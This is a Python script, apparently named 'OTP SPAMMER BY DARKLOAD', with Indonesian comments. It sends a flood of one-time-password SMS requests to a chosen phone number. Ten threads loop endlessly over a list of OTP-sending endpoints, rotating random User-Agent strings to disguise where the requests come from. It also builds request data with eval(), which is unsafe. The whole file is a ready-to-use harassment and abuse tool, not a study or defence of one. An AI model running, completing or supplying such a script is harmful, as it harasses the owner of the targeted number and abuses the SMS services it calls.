#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import requests
import threading
import time
import random
import sys
from fake_useragent import UserAgent

# ===================== KONFIGURASI =====================
TARGET_NUMBER = "628123456789"  # GANTI DENGAN NOMOR TARGET
THREADS = 10                    # Jumlah thread (hati-hati)
DELAY_MIN = 1                   # Delay minimum antar request (detik)
DELAY_MAX = 3                   # Delay maksimum
LOOP = True                     # True = terus berjalan sampai di-stop

# Daftar endpoint OTP (contoh, ganti dengan yang valid)
# Format: (method, url, payload_template, headers_template)
# Gunakan '{{number}}' sebagai placeholder nomor
ENDPOINTS = [
    ("POST", "https://example.com/api/otp", {"phone": "{{number}}"}, {"User-Agent": "{{ua}}"}),
    ("POST", "https://api2.example.com/send", {"msisdn": "{{number}}"}, {"Accept": "application/json"}),
    # Tambahkan lebih banyak endpoint di sini
]

# ===================== FUNGSI UTAMA =====================
ua = UserAgent()

def send_otp(endpoint):
    method, url, payload, headers = endpoint
    # Ganti placeholder
    payload_str = str(payload).replace("{{number}}", TARGET_NUMBER)
    headers_str = str(headers).replace("{{ua}}", ua.random)
    try:
        if method.upper() == "POST":
            resp = requests.post(url, data=eval(payload_str), headers=eval(headers_str), timeout=10)
        else:
            resp = requests.get(url, params=eval(payload_str), headers=eval(headers_str), timeout=10)
        print(f"[+] {url} -> {resp.status_code}")
        return resp.status_code == 200
    except Exception as e:
        print(f"[-] Error {url}: {e}")
        return False

def worker():
    while LOOP:
        endpoint = random.choice(ENDPOINTS)
        send_otp(endpoint)
        delay = random.uniform(DELAY_MIN, DELAY_MAX)
        time.sleep(delay)

def main():
    print("🔥 OTP SPAMMER BY DARKLOAD")
    print(f"📱 Target: {TARGET_NUMBER}")
    print(f"🧵 Threads: {THREADS}")
    print("⚠️ Tekan Ctrl+C untuk berhenti\n")
    threads = []
    for _ in range(THREADS):
        t = threading.Thread(target=worker)
        t.daemon = True
        t.start()
        threads.append(t)
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n🛑 Dihentikan oleh user.")
        sys.exit(0)

if __name__ == "__main__":
    main()
